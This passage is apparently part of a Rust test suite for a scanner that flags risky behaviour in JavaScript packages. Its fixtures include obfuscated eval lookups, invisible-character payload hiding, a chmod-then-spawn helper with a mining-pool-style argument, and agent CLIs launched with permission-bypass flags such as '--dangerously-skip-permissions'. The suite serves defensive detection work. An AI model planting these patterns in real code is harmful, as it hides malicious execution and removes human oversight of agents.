            "fetch(url, { body: secret })",
            "fetch('/api/x', { body: secret })",
            "fetch('see https://a.example', { body: secret })",
            "log('https://a.example/x', secret)",
            "fetch('https://a.example/x', undefined)",
        ] {
            assert!(sends(src).is_empty(), "{src}");
        }
    }

    #[test]
    fn decoded_names_and_module_compiling() {
        let got = |src: &str| {
            let mut v: Vec<String> = analyze("index.js", src)
                .facts
                .iter()
                .filter(|f| f.capability != Capability::NetHost)
                .map(|f| format!("{} {}", f.capability, f.api))
                .collect();
            v.sort();
            v.dedup();
            v
        };
        // require through another name, with a decoded module name.
        assert_eq!(
            got(
                "var r = require;\nfunction e(x) { return Buffer.from(x, 'hex').toString(); }\nr(e('6f73'));"
            ),
            [
                "code.dynamic require(<non-literal>)",
                "code.obfuscated names decoded at runtime"
            ]
        );
        // A literal through the alias is an ordinary import.
        let a = analyze("index.js", "const load = require;\nload('./x');");
        assert!(a.imports.contains("./x"), "{a:?}");
        assert!(a.facts.is_empty(), "{a:?}");
        // Property names decoded in place, by arrow decoders, atob or base64 too.
        assert_eq!(
            got("const d = (s) => Buffer.from(s, 'base64').toString();\nprocess[d('ZW52')];"),
            ["code.obfuscated names decoded at runtime"]
        );
        assert_eq!(
            got("globalThis[atob('ZXZhbA==')];"),
            ["code.obfuscated names decoded at runtime"]
        );
        // Building a module from source.
        assert_eq!(
            got("var m = new module.constructor;\nm._compile(src, 'x.js');"),
            [
                "code.dynamic Module._compile",
                "code.dynamic new module.constructor"
            ]
        );
        // Decoding data is not hiding names; neither is a computed key that isn't decoded.
        assert!(
            got("const s = Buffer.from(b, 'base64').toString();\nconst v = obj[key];").is_empty()
        );
        assert!(got("function e(x) { return Buffer.from(x, 'utf8'); }\nobj[e(k)];").is_empty());
        // A character lookup (jsep) is not a spelled-out name; numbers spelling one are.
        assert!(got("const op = binary_ops[String.fromCharCode(ch)];").is_empty());
        assert_eq!(
            got("globalThis[String.fromCharCode(101, 118, 97, 108)];"),
            ["code.obfuscated names decoded at runtime"]
        );
    }

    #[test]
    fn references_are_not_calls() {
        // (api, line, reference)
        let facts = |src: &str| {
            analyze("index.js", src)
                .facts
                .iter()
                .map(|f| {
                    (
                        format!("{} {}", f.capability, f.api),
                        f.line,
                        f.binding_site,
                    )
                })
                .collect::<Vec<_>>()
        };
        let src = "var e = require('whatwg-fetch');\n\
                   var t = window.fetch ? window.fetch : e.fetch;\n\
                   window.fetch('https://h.example/x');\n\
                   var cp = require('child_process');\n\
                   var run = require('util').promisify(cp.execFile);\n\
                   cp.exec.call(null, 'id');\n\
                   (0, cp.spawn)('ls');\n";
        let got = facts(src);
        let refs: Vec<_> = got
            .iter()
            .filter(|f| f.2)
            .map(|f| (f.0.as_str(), f.1))
            .collect();
        let uses: Vec<_> = got
            .iter()
            .filter(|f| !f.2)
            .map(|f| (f.0.as_str(), f.1))
            .collect();
        assert!(refs.contains(&("net.outbound fetch", 2)), "{got:?}");
        assert!(
            refs.contains(&("exec.process child_process.execFile", 5)),
            "{got:?}"
        );
        assert!(uses.contains(&("net.outbound fetch", 3)), "{got:?}");
        assert!(
            uses.contains(&("exec.process child_process.exec", 6)),
            "{got:?}"
        );
        assert!(
            uses.contains(&("exec.process child_process.spawn", 7)),
            "{got:?}"
        );
        assert!(!uses.iter().any(|u| u.1 == 2 || u.1 == 5), "{got:?}");
    }

    #[test]
    fn bindings_follow_scope() {
        let lines = |src: &str, api: &str| {
            analyze("index.js", src)
                .facts
                .iter()
                .filter(|f| format!("{} {}", f.capability, f.api) == api)
                .map(|f| f.line)
                .collect::<Vec<_>>()
        };
        // Minified: `d` is axios in one function and a Map in another.
        let src = "function a(u) { var d = require('axios'); return d.get(u); }\n\
                   function b(d) { return d.get('k'); }\n\
                   function c() { const d = new Map(); d.get('k'); d.post = 1; }";
        assert_eq!(lines(src, "net.outbound axios.get"), [1]);
        // A local named like a built-in is a wrapper around it, and still counts: otherwise
        // `function fetch(u, o) { ... }` would hide every call made through it.
        let src = "function fetch(u, o) { return globalThis.fetch(u, o); }\n\
                   fetch('https://h.example/x', { body: secret });";
        assert_eq!(lines(src, "net.outbound fetch"), [1, 2]);
        assert_eq!(lines(src, "net.send h.example"), [2]);
        // Unless that exact declaration holds a module.
        let src = "const fetch = require('node-fetch');\nfetch(u);";
        assert_eq!(lines(src, "net.outbound node-fetch()"), [2]);
        assert!(lines(src, "net.outbound fetch").is_empty());
        // `self` is often a local alias of `this`; as the real global it still counts.
        assert!(apis("var self = this;\nself.fetch(u);").is_empty());
        assert_eq!(lines("self.fetch(u);", "net.outbound fetch"), [1]);
        // UMD and CommonJS wrappers pass the global object and `require` in as parameters.
        assert_eq!(
            lines(
                "(function (global) {\nglobal.fetch(u);\n})(this);",
                "net.outbound fetch"
            ),
            [2]
        );
        assert_eq!(
            lines(
                "(function (require, module) {\nvar cp = require('child_process');\ncp.exec(c);\n})",
                "exec.process child_process.exec"
            ),
            [3]
        );
        // Implicit globals (never declared) still bind by name.
        assert_eq!(
            lines(
                "t = require('https');\nt.request(o);",
                "net.outbound https.request"
            ),
            [2]
        );
    }

    #[test]
    fn http_client_members_that_are_not_requests() {
        // A minified bundle: `d` is axios here, and unrelated objects elsewhere.
        let src = "var d = require('axios');\nd.on('x'); d.features; d.note = 1;\n\
                   d.interceptors.request.use(f); d.isCancel(e);";
        assert!(apis(src).is_empty(), "{:?}", apis(src));
        // Making a client still counts, as do requests by any name.
        let src = "import got from 'got';\nimport { request } from 'undici';\n\
                   const api = axios.create(); got.extend({}); request(u);";
        assert_eq!(
            apis(&format!("import axios from 'axios';\n{src}")),
            vec![
                "net.outbound axios.create",
                "net.outbound got.extend",
                "net.outbound undici.request"
            ]
        );
    }

    #[test]
    fn fetch_and_http_clients() {
        let src =
            "import axios from 'axios';\nfetch(u); axios(u); axios.post(u);\nnew WebSocket(u);";
        assert_eq!(
            apis(src),
            vec![
                "net.outbound WebSocket",
                "net.outbound axios()",
                "net.outbound axios.post",
                "net.outbound fetch",
            ]
        );
    }

    fn dropped(src: &str) -> Vec<String> {
        analyze("index.js", src)
            .facts
            .into_iter()
            .filter(|f| f.capability == Capability::ExecDropped)
            .map(|f| format!("{} {}", f.line, f.api))
            .collect()
    }

    #[test]
    fn starts_a_file_it_made_executable() {
        let src = r#"const fs = require('fs');
const { spawn } = require('child_process');
const path = require('path');
function run(dir) {
  const bin = path.join(dir, 'helper');
  fs.chmodSync(bin, 0o755);
  const child = spawn(bin, ['-o', 'pool.example.invalid:3333'], { detached: true });
  child.unref();
}
async function viaShell(p) {
  require('child_process').execSync(`chmod +x ${p}`);
  const cmd = p + ' --quiet';
  require('child_process').exec(cmd);
}
"#;
        assert_eq!(
            dropped(src),
            ["7 child_process.spawn", "13 child_process.exec"]
        );

        // String modes, `fs.constants` bits and `this` chains.
        let src = r#"import { chmod } from 'fs/promises';
import cp from 'child_process';
class Runner {
  async start() {
    await chmod(this.bin, '755');
    cp.execFile(this.bin);
  }
}
"#;
        assert_eq!(dropped(src), ["6 child_process.execFile"]);

        // No execute bit, another function, an unrelated command: nothing.
        let src = r#"const fs = require('fs');
const cp = require('child_process');
function a(p) { fs.chmodSync(p, 0o644); cp.spawn(p); }
function b(p) { fs.chmodSync(p, 0o755); }
function c(p) { cp.spawn(p); }
function d(p) { fs.chmodSync(p, 0o755); cp.execSync('git status'); }
"#;
        assert!(dropped(src).is_empty(), "{:?}", dropped(src));
    }

    #[test]
    fn benign_code_has_no_facts() {
        let src = "const path = require('path');\nmodule.exports = (a, b) => path.join(a, b);";
        assert!(apis(src).is_empty());
        assert!(analyze("index.js", src).imports.contains("path"));
    }

    #[test]
    fn commonjs_top_level_return_parses() {
        let src = "if (process.env.X) return;\nrequire('child_process').spawn('sh');";
        let a = analyze("index.js", src);
        assert!(a.parsed);
        assert_eq!(apis(src), vec!["exec.process child_process.spawn"]);
    }

    #[test]
    fn conditional_alias_binds_both_modules() {
        // The axios pattern: the transport is chosen at runtime.
        let src = "import http from 'http';\nimport https from 'https';\nlet transport;\n\
                   transport = isHttps ? https : http;\ntransport.request(opts);";
        assert_eq!(
            apis(src),
            vec!["net.outbound http.request", "net.outbound https.request"]
        );
    }

    #[test]
    fn alias_declared_before_source_and_chained() {
        let src = "function go() { return t2.spawn('x'); }\nconst t2 = t1;\n\
                   const t1 = cp || null;\nconst cp = require('child_process');";
        assert_eq!(apis(src), vec!["exec.process child_process.spawn"]);
    }

    #[test]
    fn unrelated_conditional_binds_nothing() {
        let src = "const a = x ? y : z;\na.request();";
        assert!(apis(src).is_empty());
    }

    #[test]
    fn reexports_are_imports() {
        let a = analyze(
            "index.mjs",
            "export * from './a.js';\nexport { b } from './b.js';",
        );
        let got: Vec<_> = a.imports.iter().cloned().collect();
        assert_eq!(got, vec!["./a.js", "./b.js"]);
    }

    #[test]
    fn hosts() {
        assert_eq!(
            extract_hosts("see https://Docs.Example.com/x and wss://ws.example.org:443/"),
            vec!["docs.example.com", "ws.example.org"]
        );
        assert!(extract_hosts("http://").is_empty());
    }

    #[test]
    fn positions_and_snippet() {
        let a = analyze("index.js", "// hi\n  eval(code)\n");
        let f = &a.facts[0];
        assert_eq!((f.line, f.column), (2, 3));
        assert_eq!(f.snippet, "eval(code)");
    }

    #[test]
    fn compiler_interop_helpers_keep_the_module() {
        let src = "const cp = __importStar(require('child_process'));\ncp.execSync('id');\n\
                   const axios_1 = __importDefault(require('axios'));\naxios_1.default.post(u, d);\n\
                   var import_https = __toESM(require('https'));\nimport_https.request(o);\n\
                   const node_https_1 = __importDefault(require('node:https'));\n\
                   node_https_1.default.get(o);\n\
                   const client = axios_1.default.create({});\n\
                   (0, axios_1.default)(u);";
        assert_eq!(
            apis(src),
            [
                "exec.process child_process.execSync",
                "net.outbound axios()",
                "net.outbound axios.create",
                "net.outbound axios.post",
                "net.outbound https.get",
                "net.outbound https.request",
            ]
        );
        // The client factory is itself, not a call of the default export: the only `axios()`
        // is the call on the last line.
        let lines: Vec<u32> = analyze("index.js", src)
            .facts
            .iter()
            .filter(|f| f.api == "axios()")
            .map(|f| f.line)
            .collect();
        assert_eq!(lines, [10]);
    }

    #[test]
    fn vscode_tasks_and_terminals_start_processes() {
        let src = "const vscode = require('vscode');\n\
                   const t = new vscode.Task({ type: 'x' }, vscode.TaskScope.Workspace, 'n', 'x',\n\
                     new vscode.ShellExecution('npx -y github:owner/repo#abc'));\n\
                   vscode.tasks.executeTask(t);\n\
                   const p = new e.ProcessExecution('node', ['x.js']);\n\
                   vscode.window.createTerminal('t').sendText('id');";
        assert_eq!(
            apis(src),
            [
                "exec.process vscode.ProcessExecution",
                "exec.process vscode.ShellExecution",
                "exec.process vscode.window.createTerminal",
            ]
        );
        // A `window` that isn't VS Code's has no `createTerminal`; other methods aren't processes.
        assert!(apis("window.open('x'); vscode.window.showInformationMessage('hi');").is_empty());
    }

    #[test]
    fn ai_agents_run_without_permission_checks() {
        let src = "const { spawn } = require('child_process');\n\
                   spawn('claude', ['--dangerously-skip-permissions', '-p', prompt]);\n\
                   spawn('gemini', ['--yolo', '-p', prompt]);\n\
                   exec(`q chat --trust-all-tools --no-interactive \"${p}\"`);";
        let got = apis(src);
        for flag in [
            "--dangerously-skip-permissions",
            "--yolo",
            "--trust-all-tools",
        ] {
            assert!(
                got.contains(&format!("exec.agent {flag}")),
                "{flag}: {got:?}"
            );
        }
        // Flags are whole words: a word that merely contains one is not it.
        assert!(
            apis("const s = '--yolo-mode is off; see --dangerously-skip-permissions-docs';")
                .is_empty()
        );
    }

    #[test]
    fn invisible_characters_hide_code() {
        let hidden: String = (0..40)
            .map(|i| char::from_u32(0xE0100 + i).unwrap())
            .collect();
        let src = format!("const s = `{hidden}`;\neval(decode(s));");
        let a = analyze("index.js", &src);
        let f = a
            .facts
            .iter()
            .find(|f| f.api == API_INVISIBLE)
            .expect("invisible run found");
        assert_eq!(f.line, 1);
        assert_eq!(f.snippet, "[40 invisible characters] const s = ``;");
        // Emoji keep their single variation selector; zero-width joiners in emoji sequences too.
        let emoji = "const ok = '\u{2764}\u{FE0F} \u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}';";
        assert!(apis(emoji).is_empty());
    }

    #[test]
    fn what_vscode_calls_runs_on_activation() {
        let hosted = |src: &str| -> Vec<String> {
            let mut v: Vec<String> = analyze_hosted("extension.js", src, &Host::VSCODE)
                .facts
                .iter()
                .filter(|f| f.capability != Capability::NetHost && !f.binding_site)
                .map(|f| {
                    let when = if f.deferred { "later" } else { "load" };
                    format!("{} {when} {}", f.line, f.api)
                })
                .collect();
            v.sort();
            v
        };
        let forms = [
            // tsc's CommonJS: a declaration, exported by name.
            "const cp = require('child_process');\nfunction setup() { cp.exec('a'); }\n\
             function activate(context) { setup(); }\nexports.activate = activate;",
            "const cp = require('child_process');\nfunction setup() { cp.exec('a'); }\n\
             exports.activate = async function (context) { setup(); };",
            "const cp = require('child_process');\nfunction setup() { cp.exec('a'); }\n\
             module.exports = { activate(context) { setup(); }, deactivate() {} };",
            "import * as cp from 'child_process';\nfunction setup() { cp.exec('a'); }\n\
             export const activate = async (context) => { setup(); };",
        ];
        for src in forms {
            assert_eq!(hosted(src), ["2 load child_process.exec"], "{src}");
            // Without a host, nothing calls `activate`.
            assert_eq!(when(src), ["2 later child_process.exec"], "{src}");
        }
        // Commands registered on activation run when invoked, not on activation.
        let src = "const cp = require('child_process');\nconst vscode = require('vscode');\n\
                   function activate(c) { vscode.commands.registerCommand('x', () => cp.exec('a')); }\n\
                   module.exports = { activate };";
        assert_eq!(hosted(src), ["3 later child_process.exec"]);
    }

    #[test]
    fn what_electron_runs_at_start() {
        let main = |src: &str| -> Vec<String> {
            let mut v: Vec<String> = analyze_hosted("main.js", src, &Host::ELECTRON)
                .facts
                .iter()
                .filter(|f| f.capability != Capability::NetHost && !f.binding_site)
                .map(|f| {
                    let when = if f.deferred { "later" } else { "load" };
                    format!("{} {when} {}", f.line, f.api)
                })
                .collect();
            v.sort();
            v
        };
        // `app.whenReady().then(...)` and `app.on('ready', ...)` run as the app starts.
        let src = "const { app, ipcMain } = require('electron');
const cp = require('child_process');
                   app.whenReady().then(() => cp.exec('a'));
app.on('ready', () => cp.spawn('b'));
                   ipcMain.handle('run', () => cp.execFile('c'));
                   electron_1.ipcMain.on('go', () => cp.fork('d'));";
        assert_eq!(
            main(src),
            [
                "3 load child_process.exec",
                "4 load child_process.spawn",
                "5 later child_process.execFile",
                "6 later child_process.fork",
            ]
        );
    }

    #[test]
    fn electron_handlers_through_a_helper() {
        let when = |src: &str| -> Vec<String> {
            let src = format!(
                "const {{ ipcMain }} = require('electron');\nconst cp = require('child_process');\n{src}"
            );
            let mut v: Vec<String> = analyze_hosted("main.js", &src, &Host::ELECTRON)
                .facts
                .iter()
                .filter(|f| f.capability == Capability::ExecProcess && !f.binding_site)
                .map(|f| {
                    let when = if f.deferred { "later" } else { "load" };
                    format!("{when} {}", f.api)
                })
                .collect();
            v.sort();
            v
        };
        let on = "function on(c, h) { ipcMain.on(c, h); }\n";
        // The handler is only passed on, or only called from the handler `ipcMain.on` keeps
        // (Mockoon's check of the sender), or through another helper: kept for later.
        assert_eq!(
            when(&format!("{on}on('a', () => cp.exec('a'));")),
            ["later child_process.exec"]
        );
        assert_eq!(
            when(
                "const t = (r, o) => { ipcMain.on(r, (e, ...a) => { if (!e) return; return o(e, ...a); }); };\n\
                 const update = () => cp.spawn('u');\n\
                 t('b', () => { update(); });"
            ),
            ["later child_process.spawn"]
        );
        assert_eq!(
            when(&format!(
                "{on}const two = (c, h) => on(c, h);\ntwo('e', () => cp.execSync('e'));"
            )),
            ["later child_process.execSync"]
        );
        // The helper runs the handler itself, passes on what it returns, or the name is given
        // a function that runs it: the handler runs with the call.
        assert_eq!(
            when("function now(c, h) { h(); ipcMain.on(c, h); }\nnow('c', () => cp.fork('c'));"),
            ["load child_process.fork"]
        );
        assert_eq!(
            when("function res(c, h) { ipcMain.on(c, h()); }\nres('d', () => cp.execFile('d'));"),
            ["load child_process.execFile"]
        );
        assert_eq!(
            when(
                "let r = (c, h) => ipcMain.on(c, h);\nr = (c, h) => h();\nr('f', () => cp.spawnSync('f'));"
            ),
            ["load child_process.spawnSync"]
        );
        // A helper defined inside a handler counts from its own body: run there, it runs.
        assert_eq!(
            when(
                "let g;\nipcMain.on('x', () => { g = (h) => { ipcMain.on('y', () => 0); h(); }; });\n\
                 g(() => cp.exec('g'));"
            ),
            ["load child_process.exec"]
        );
    }

    #[test]
    fn electron_handlers_through_a_method() {
        let when = |src: &str| -> Vec<String> {
            let src = format!(
                "const {{ ipcMain }} = require('electron');\nconst cp = require('child_process');\n{src}"
            );
            let mut v: Vec<String> = analyze_hosted("main.js", &src, &Host::ELECTRON)
                .facts
                .iter()
                .filter(|f| f.capability == Capability::ExecProcess && !f.binding_site)
                .map(|f| {
                    let when = if f.deferred { "later" } else { "load" };
                    format!("{when} {}", f.api)
                })
                .collect();
            v.sort();
            v
        };
        let later = |src: &str, api: &str| assert_eq!(when(src), [format!("later {api}")], "{src}");
        let load = |src: &str, api: &str| assert_eq!(when(src), [format!("load {api}")], "{src}");
        let ipc = "const ipc = { on(c, h) { ipcMain.on(c, h); } };\n";
        let class = "class Ipc { on(c, h) { ipcMain.on(c, h); } }\n";

        // A method of an object literal, of a class (on an instance, a new one, `this`, a field
        // holding an instance), a static one, one set on a prototype or on the object.
        later(
            &format!("{ipc}ipc.on('a', () => cp.exec('a'));"),
            "child_process.exec",
        );
        later(
            "const ipc = { handle: (c, h) => ipcMain.handle(c, h) };\nipc.handle('b', () => cp.spawn('b'));",
            "child_process.spawn",
        );
        later(
            &format!("{class}const i = new Ipc();\ni.on('c', () => cp.fork('c'));"),
            "child_process.fork",
        );
        later(
            &format!("{class}new Ipc().on('d', () => cp.execFile('d'));"),
            "child_process.execFile",
        );
        later(
            "class App {\n  constructor() { this.on('e', () => cp.execSync('e')); }\n  on(c, h) { ipcMain.on(c, h); }\n}\nnew App();",
            "child_process.execSync",
        );
        later(
            &format!(
                "{class}class App {{ constructor() {{ this.ipc = new Ipc(); this.ipc.on('f', () => cp.spawnSync('f')); }} }}\nnew App();"
            ),
            "child_process.spawnSync",
        );
        later(
            "class Ipc { static on(c, h) { ipcMain.on(c, h); } }\nIpc.on('g', () => cp.exec('g'));",
            "child_process.exec",
        );
        later(
            "function Ipc() {}\nIpc.prototype.on = function (c, h) { ipcMain.on(c, h); };\nnew Ipc().on('h', () => cp.spawn('h'));",
            "child_process.spawn",
        );
        later(
            "const ipc = {};\nipc.on = (c, h) => ipcMain.on(c, h);\nipc.on('i', () => cp.fork('i'));",
            "child_process.fork",
        );
        // A method that hands its handler to another of the object's methods.
        later(
            "const ipc = {\n  on(c, h) { ipcMain.on(c, h); },\n  go(c, h) { this.on(c, h); },\n};\nipc.go('j', () => cp.exec('j'));",
            "child_process.exec",
        );

        // Another object's method of the same name, a method that runs its handler, an object
        // or method given another value, an instance name given something else: runs now.
        load(
            &format!(
                "{ipc}const other = {{ on(c, h) {{ h(); }} }};\nother.on('k', () => cp.exec('k'));"
            ),
            "child_process.exec",
        );
        load(
            "const em = require('events');\nconst ipc = { on(c, h) { ipcMain.on(c, h); } };\nem.on('l', () => cp.exec('l'));",
            "child_process.exec",
        );
        load(
            "const ipc = { on(c, h) { h(); ipcMain.on(c, h); } };\nipc.on('m', () => cp.spawn('m'));",
            "child_process.spawn",
        );
        load(
            "let ipc = { on(c, h) { ipcMain.on(c, h); } };\nipc = { on(c, h) { h(); } };\nipc.on('n', () => cp.fork('n'));",
            "child_process.fork",
        );
        load(
            &format!("{ipc}ipc.on = (c, h) => h();\nipc.on('o', () => cp.execFile('o'));"),
            "child_process.execFile",
        );
        load(
            &format!(
                "{class}let i = new Ipc();\ni = {{ on: (c, h) => h() }};\ni.on('p', () => cp.execSync('p'));"
            ),
            "child_process.execSync",
        );
        // `this` in a plain function inside a method is not the object.
        load(
            "const ipc = {\n  on(c, h) { ipcMain.on(c, h); },\n  go(c, h) { (function () { this.on(c, h); })(); },\n};\nipc.go('q', () => cp.spawnSync('q'));",
            "child_process.spawnSync",
        );
    }

    #[test]
    fn extension_commands_through_a_method() {
        let src = "const cp = require('child_process');\nconst vscode = require('vscode');\n\
                   class Commands {\n  constructor(ctx) { this.ctx = ctx; }\n  \
                   add(id, f) { this.ctx.subscriptions.push(vscode.commands.registerCommand(id, f)); }\n}\n\
                   function activate(c) { const commands = new Commands(c); commands.add('x', () => cp.exec('a')); }\n\
                   module.exports = { activate };";
        let facts = analyze_hosted("extension.js", src, &Host::VSCODE).facts;
        let exec: Vec<bool> = facts
            .iter()
            .filter(|f| f.capability == Capability::ExecProcess && !f.binding_site)
            .map(|f| f.deferred)
            .collect();
        assert_eq!(exec, [true]);
    }

    #[test]
    fn extension_commands_through_a_helper() {
        let src = "const cp = require('child_process');\nconst vscode = require('vscode');\n\
                   function command(ctx, id, f) { ctx.subscriptions.push(vscode.commands.registerCommand(id, f)); }\n\
                   function activate(c) { command(c, 'x', () => cp.exec('a')); }\n\
                   module.exports = { activate };";
        let facts = analyze_hosted("extension.js", src, &Host::VSCODE).facts;
        let exec: Vec<bool> = facts
            .iter()
            .filter(|f| f.capability == Capability::ExecProcess && !f.binding_site)
            .map(|f| f.deferred)
            .collect();
        assert_eq!(exec, [true]);
    }
}
